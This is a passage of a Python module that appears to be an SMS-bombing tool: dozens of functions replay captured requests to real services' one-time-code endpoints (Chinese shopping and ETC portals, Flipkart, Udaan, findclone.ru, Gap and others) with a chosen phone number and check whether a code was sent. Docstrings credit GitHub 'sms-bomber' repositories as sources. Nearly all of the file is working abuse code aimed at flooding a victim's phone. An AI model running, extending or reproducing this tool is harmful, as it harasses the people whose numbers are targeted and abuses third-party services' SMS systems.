    headers = {"Sign": "ec2a7ab3f8256de62bf8e19af05bcd96", "Accept-Language": "zh-CN,zh;q=0.9", "App-Client": "app-wanlshop", "uuid": "7c4f393251db4a4e9934316325dd9850", "User-Agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0", "Content-Type": "application/json", "Host": "mall.hbyuanjiao.cn", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"}
    url = 'https://mall.hbyuanjiao.cn/api/wanlshop/sms/send'
    payload = _json.loads("{\"event\": \"register\", \"mobile\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://mall.hbyuanjiao.cn/', timeout=(8, 20), verify=False)
            logger.info(f'环源交 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'环源交 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'环源交失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----环源交{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'环源交：发送失败 {str(j)[:120]}')
    return None


def ufans(tab, browser, phone, dry_run=True):
    """有饭（api.ufans.cn）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_241，纯 HTTP GET、无图形码。
    """
    import json as _json

    import requests

    headers = {"X-Client-Device": "vivo|iPA2375|2", "X-App-Version": "2.0.45", "platform": "app", "X-API-Version": "2.0.0", "User-Agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0", "Host": "api.ufans.cn", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"}
    url = 'https://api.ufans.cn/sharkc-app/check-phone'
    payload = None
    qparams = _json.loads("{\"phone\": \"19900000000\"}".replace("19900000000", phone))

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.ufans.cn/', timeout=(8, 20), verify=False)
            logger.info(f'有饭 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'有饭 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('GET', url, params=qparams, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'有饭失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----有饭{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'有饭：发送失败 {str(j)[:120]}')
    return None


def gsxetc(tab, browser, phone, dry_run=True):
    """广西ETC（wj.cong.gsxetc.cn）短信接口（2026-12-26 实测）

    来自 GitHub `Jo-Year/smsboom` 的 Sms/index.html smsFunctions 捕获重放 send_sms_110，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Host": "wj.cong.gsxetc.cn", "Connection": "keep-alive", "content-type": "application/json", "authorization": "", "Accept-Encoding": "gzip,compress,br,deflate", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36", "Referer": "https://servicewechat.com/wx207c9f0330042ec0/22/page-frame.html"}
    url = 'https://wj.cong.gsxetc.cn/index/common/send_code'
    payload = _json.loads("{\"phone\": \"19900000000\"}".replace("19900000000", phone))

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://wj.cong.gsxetc.cn/', timeout=(8, 20), verify=False)
            logger.info(f'广西ETC dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'广西ETC dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'广西ETC失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----广西ETC{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'广西ETC：发送失败 {str(j)[:120]}')
    return None


def workindia(tab, browser, phone, dry_run=True):
    """workindia（api.workindia.in）短信接口（2026-12-26 实测）

    来自 GitHub `india1gameinfo-droid/Sms-bomber-api` 的 api.json 捕获重放（workindia，GET）。
    """
    import requests

    url = 'https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no=' + phone + '&version_number=623'

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Mobile Safari/537.36'),
        'Accept': 'application/json',
    })

    if dry_run:
        try:
            r = sess.get('https://api.workindia.in/', timeout=(8, 20), verify=False)
            logger.info(f'workindia dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'workindia dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'workindia失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----workindia{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = (isinstance(j, dict) and j.get('was_code_generated') is True
              and j.get('otp_limit_exceeded') is False)
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'workindia：发送失败 {str(j)[:120]}')
    return None


def apex4u(tab, browser, phone, dry_run=True):
    """apex4u（api.apex4u.com）短信接口（2026-12-26 实测）

    来自 GitHub `cyberarafatofficial/SMS-BOOMBER` main.py 的 api_apex4u 捕获重放（POST）。
    """
    import requests

    url = 'https://api.apex4u.com/api/auth/login'
    headers = {'content-type': 'application/json'}

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Mobile Safari/537.36'),
    })

    if dry_run:
        try:
            r = sess.get('https://api.apex4u.com/', timeout=(8, 20), verify=False)
            logger.info(f'apex4u dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'apex4u dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'phoneNumber': phone}, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'apex4u失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----apex4u{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = isinstance(j, dict) and j.get('OtpExist') is True
    except Exception:
        ok = False
    if ok:
        return '{"OtpExist": true}'
    logger.info(f'apex4u：发送失败 {str(j)[:120]}')
    return None


def bdtickets(tab, browser, phone, dry_run=True):
    """bdtickets（api.bdtickets.com:20100）短信接口（2026-12-26 实测）

    来自 GitHub `LazyBoy-Me/bd-bomber-engine` apis.json 的 bdtickets 捕获重放（POST）。
    """
    import requests

    url = 'https://api.bdtickets.com:20100/v1/auth'
    headers = {'content-type': 'application/json', 'origin': 'https://bdtickets.com',
               'referer': 'https://bdtickets.com/', 'user-agent': 'Mozilla/5.0'}

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.bdtickets.com/', timeout=(8, 20), verify=False)
            logger.info(f'bdtickets dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'bdtickets dry-run 异常 {type(e).__name__}')
        return None

    payload = {'createUserCheck': True, 'phoneNumber': '+88' + phone, 'applicationChannel': 'WEB_APP'}
    try:
        r = sess.post(url, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'bdtickets失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----bdtickets{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = isinstance(j, dict) and j.get('message') == 'OTP_GENERATED'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'bdtickets：发送失败 {str(j)[:120]}')
    return None


def findclone(tab, browser, phone, dry_run=True):
    """findclone（findclone.ru）短信接口（2026-12-26 实测）

    来自 GitHub `Pinaplast/opensmsbomber` services_final.json 的 findclone-ru 捕获重放（POST 表单）。
    电话格式化为 +7 后 10 位。
    """
    import requests

    url = 'https://findclone.ru/register'
    headers = {'User-Agent': ('Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
                              '(KHTML, like Gecko) Chrome/126.0.6478.122 Mobile Safari/537.36')}

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://findclone.ru/', timeout=(8, 20), verify=False)
            logger.info(f'findclone dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'findclone dry-run 异常 {type(e).__name__}')
        return None

    payload = {'phone': '+7' + phone[-10:]}
    try:
        r = sess.post(url, data=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'findclone失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----findclone{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = isinstance(j, dict) and ('session_key' in j or 'pin_size' in j) and 'Error' not in j
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'findclone：发送失败 {str(j)[:120]}')
    return None


def udaan(tab, browser, phone, dry_run=True):
    """Udaan（auth.udaan.com）短信接口（2026-12-26 实测）

    来自 GitHub `codexsukuna/sms-bomber-api` app.py 的 APIS 列表（Udaan，POST 表单）。
    """
    import requests

    url = 'https://auth.udaan.com/api/otp/send?client_id=udaan-v2&whatsappConsent=true'
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'x-app-id': 'udaan-auth'}

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://auth.udaan.com/', timeout=(8, 20), verify=False)
            logger.info(f'udaan dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'udaan dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'mobile': phone}, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'udaan失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----udaan{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = isinstance(j, dict) and 'Sent OTP successfully' in str(j.get('message') or '')
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'udaan：发送失败 {str(j)[:120]}')
    return None


def flipkart(tab, browser, phone, dry_run=True):
    """Flipkart（rome.api.flipkart.com）短信接口（2026-12-26 实测）

    来自 GitHub `soniyanainnain148-max/SMS-BOMBER-API-HUB` lib/services.js SERVICES 的 flipkart 捕获重放（POST）。
    """
    import json as _json

    import requests

    headers = {"user-agent": "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36", "accept": "application/json, text/plain, */*", "accept-language": "en-IN,en;q=0.9", "sec-ch-ua": "\"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\", \"Google Chrome\";v=\"131\"", "sec-ch-ua-mobile": "?1", "sec-ch-ua-platform": "\"Android\"", "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-site", "sec-fetch-user": "?1", "upgrade-insecure-requests": "1", "origin": "https://www.flipkart.com", "referer": "https://www.flipkart.com/", "content-type": "application/json", "x-user-agent": "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36 FKUA/website/42/website/Desktop"}
    url = 'https://rome.api.flipkart.com/api/7/user/otp/generate'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://rome.api.flipkart.com/', timeout=(8, 20), verify=False)
            logger.info(f'flipkart dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'flipkart dry-run 异常 {type(e).__name__}')
        return None

    digits = phone[-10:]
    payload = _json.dumps({"loginId": "+91" + digits})
    try:
        r = sess.post(url, data=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'flipkart失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----flipkart{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = isinstance(j, dict) and bool((j.get("RESPONSE") or {}).get("requestId"))
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'flipkart：发送失败 {str(j)[:120]}')
    return None


def aptekaplus(tab, browser, phone, dry_run=True):
    """Aptekaplus（aptekaplus.kz）短信接口（2026-12-26 实测）

    来自 GitHub `trezev/bloodtrail-sms-bomber` data.json 的 Aptekaplus 捕获重放（POST，+7 号码）。
    """
    import requests

    url = 'https://aptekaplus.kz/api/auth/v1/code'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14) Mobile',
               'Content-Type': 'application/json'}

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://aptekaplus.kz/', timeout=(8, 20), verify=False)
            logger.info(f'aptekaplus dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'aptekaplus dry-run 异常 {type(e).__name__}')
        return None

    payload = {'username': '+7' + phone[-10:]}
    try:
        r = sess.post(url, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'aptekaplus失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----aptekaplus{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = (r.status_code == 200 and text == 'OK')
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'aptekaplus：发送失败 {str(j)[:120]}')
    return None


def gapim(tab, browser, phone, dry_run=True):
    """Gap（core.gap.im）短信接口（2026-12-26 实测）

    来自 GitHub `mohammad-nouri/SMS-CALL-BOMBER` SMS.py 的 API_LIST（Gap SMS，GET，+98 号码）。
    """
    import requests

    url = 'https://core.gap.im/v1/user/add.json'
    digits = phone[-10:]
    params = {'mobile': '+98' + digits}

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 14) Mobile'})

    if dry_run:
        try:
            r = sess.get('https://core.gap.im/', timeout=(8, 20), verify=False)
            logger.info(f'gapim dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'gapim dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params=params, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'gapim失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----gapim{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = isinstance(j, dict) and j.get('status') == 'success'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'gapim：发送失败 {str(j)[:120]}')
    return None


def job5156(tab, browser, phone, dry_run=True):
    """求职5156（eyasapi.job5156.com）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP GET、无图形码。
    """
    import json as _json

    import requests

    headers = {"Cookie": "area=14010000;appType=app;appVersion=android-11.32.0;uuid=97995388-a405-4c0e-9edc-f7ab1251674e;os=android-14;hardware=iPA2375;accountFrom=5010017;sensors_distinct_id=4c5cd0f9e2100d36;oaid=97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d;", "appType": "app", "posTypeNewFlag": "true", "version": "2.0", "User-Agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36", "Host": "eyasapi.job5156.com", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"}
    url = 'https://eyasapi.job5156.com/verify/dynamic/login'
    payload = None
    qparams = _json.loads("{\"mobile\": \"19900000000\", \"isCheckAccount\": \"false\"}".replace("19900000000", phone))

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://eyasapi.job5156.com/', timeout=(8, 20), verify=False)
            logger.info(f'求职5156 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'求职5156 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('GET', url, params=qparams, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'求职5156失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----求职5156{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'求职5156：发送失败 {str(j)[:120]}')
    return None


def youton(tab, browser, phone, dry_run=True):
    """优通网络（pay.youtonwangluo.cn）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Host": "pay.youtonwangluo.cn", "charset": "utf-8", "User-Agent": "1", "content-type": "application/x-www-form-urlencoded", "Referer": "https://servicewechat.com/wx88cbdb89891347e3/27/page-frame.html"}
    url = 'https://pay.youtonwangluo.cn/app/noToken/getVerifiedCode'
    payload = _json.loads("{\"phone\": \"19900000000\", \"type\": \"1\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://pay.youtonwangluo.cn/', timeout=(8, 20), verify=False)
            logger.info(f'优通网络 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'优通网络 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, data=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'优通网络失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----优通网络{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'优通网络：发送失败 {str(j)[:120]}')
    return None


def scjt(tab, browser, phone, dry_run=True):
    """四川交通ETC（apikfscetc.scjtonline.cn）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Accept-Encoding": "gzip,compress,br,deflate", "User-Agent": "Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android", "content-type": "application/x-www-form-urlencoded", "Referer": "https://servicewechat.com/wx27a57fc3627c3717/184/page-frame.html"}
    url = 'https://apikfscetc.scjtonline.cn/etc-pubapi/sms/send'
    payload = _json.loads("{\"signature\": \"123\", \"phone\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://apikfscetc.scjtonline.cn/', timeout=(8, 20), verify=False)
            logger.info(f'四川交通ETC dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'四川交通ETC dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, data=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'四川交通ETC失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----四川交通ETC{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '2000'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'四川交通ETC：发送失败 {str(j)[:120]}')
    return None


def etcjz(tab, browser, phone, dry_run=True):
    """交通ETC（qtzl.etcjz.cn）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Accept-Encoding": "gzip,compress,br,deflate", "User-Agent": "Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android", "content-type": "application/json;charset=UTF-8", "access-token": "", "Referer": "https://servicewechat.com/wx008c60533388527a/404/page-frame.html"}
    url = 'https://qtzl.etcjz.cn/newProd/prod/iaw/portal/sendCode'
    payload = _json.loads("{\"loginSource\": \"69af303ba2eb4608a099163f0d2a5dbd\", \"accessToken\": \"\", \"customerId\": \"\", \"mobile\": \"19900000000\", \"businessType\": 0}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://qtzl.etcjz.cn/', timeout=(8, 20), verify=False)
            logger.info(f'交通ETC dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'交通ETC dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'交通ETC失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----交通ETC{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'交通ETC：发送失败 {str(j)[:120]}')
    return None


def gzygxy(tab, browser, phone, dry_run=True):
    """贵阳医学院（sso.gzygxy.com）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"user-agent": "Dart/2.17 (dart:io)", "version": "383", "app-code": "android-user", "host": "sso.gzygxy.com", "content-type": "application/json; charset=utf-8"}
    url = 'https://sso.gzygxy.com/verify-code/get'
    payload = _json.loads("{\"param\": {\"mobile\": \"19900000000\", \"existUserVerify\": false}, \"type\": \"SMS_VERIFY_CODE_V3\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://sso.gzygxy.com/', timeout=(8, 20), verify=False)
            logger.info(f'贵阳医学院 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'贵阳医学院 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'贵阳医学院失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----贵阳医学院{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and isinstance(j.get('data'), dict) and bool(j['data'].get('key'))
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'贵阳医学院：发送失败 {str(j)[:120]}')
    return None


def yeshi(tab, browser, phone, dry_run=True):
    """夜视（api.yeshi.me）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"os": "1", "channel": "vivo", "appVersion": "1.3.8", "Authorization": "", "deviceId": "4b3b13eb-7eb2-4c09-983c-b217974c6d6b", "Content-Type": "application/json; charset=UTF-8", "Host": "api.yeshi.me", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "User-Agent": "okhttp/5.1.0"}
    url = 'https://api.yeshi.me/yeshi/v1/sms/sendSmsVerify'
    payload = _json.loads("{\"bizCode\": \"foresightx_login\", \"phone\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.yeshi.me/', timeout=(8, 20), verify=False)
            logger.info(f'夜视 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'夜视 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'夜视失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----夜视{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('success') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'夜视：发送失败 {str(j)[:120]}')
    return None


def kelas(tab, browser, phone, dry_run=True):
    """驾考类（ykt.kelas.cn）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Authorization": "Bearer", "user-agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0", "Content-Type": "application/json", "Host": "ykt.kelas.cn", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"}
    url = 'https://ykt.kelas.cn/driver-api/login/send-sms'
    payload = _json.loads("{\"phone_number\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://ykt.kelas.cn/', timeout=(8, 20), verify=False)
            logger.info(f'驾考类 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'驾考类 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'驾考类失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----驾考类{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('success') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'驾考类：发送失败 {str(j)[:120]}')
    return None


def oqishang(tab, browser, phone, dry_run=True):
    """oqishang（api.oqishang.com）短信接口（2026-12-26 实测）

    来自 GitHub `jie240/sms-load-text` 的短信测压.py 捕获重放，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"X-Auth-Token": "", "X-Client": "android/2.12.2", "Accept": "application/json, text/plain,,image/webp, */*", "X-Mid": "dW5rbm93bg==", "X-Info": "eyJhcHBfdmVyc2lvbiI6IjIuMTIuMiIsImRldmljZV9tb2RlbCI6ImlQQTIzNzUiLCJkZXZpY2Vfb3MiOiJBbmRyb2lkIiwicmVzb2x1dGlvbiI6IjI4MDAqMTk2OCIsImRldmljZV9tYW51ZmFjdHVyZXIiOiJ2aXZvIiwibWFjIjoidW5rbm93biIsImNhcnJpZXIiOiLmnKrnn6UiLCJpbWVpIjoidW5rbm93biIsImRldmljZV9vc192ZXJzaW9uIjoiMTQiLCJjdXN0b21lcl9pZCI6Ii0xIiwibmV0d29ya190eXBlIjoiV2lGaSIsImFuZHJvaWRfaWQiOiJ1bmtub3duIiwib2FpZCI6Ijk3NTkzYjg0NDM3MGNlN2FkZjM5ODUxMjNjODFiODljMTIyNjI5YTdlNDQzZmY3MDcwMDg2NmY2NjI3OTM5MWQifQ==", "X-Platform": "vivo", "Accept-Encoding": "identity", "X-Device-Id": "ef3f206f-5646-4a06-a5fe-e4f4cf57219f", "Content-Type": "application/json; charset=UTF-8", "Host": "api.oqishang.com", "Connection": "Keep-Alive", "User-Agent": "okhttp/4.9.0"}
    url = 'https://api.oqishang.com/v1/auth/sms'
    payload = _json.loads("{\"mobile\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.oqishang.com/', timeout=(8, 20), verify=False)
            logger.info(f'oqishang dry-run 站点状态 {r.status_code}')
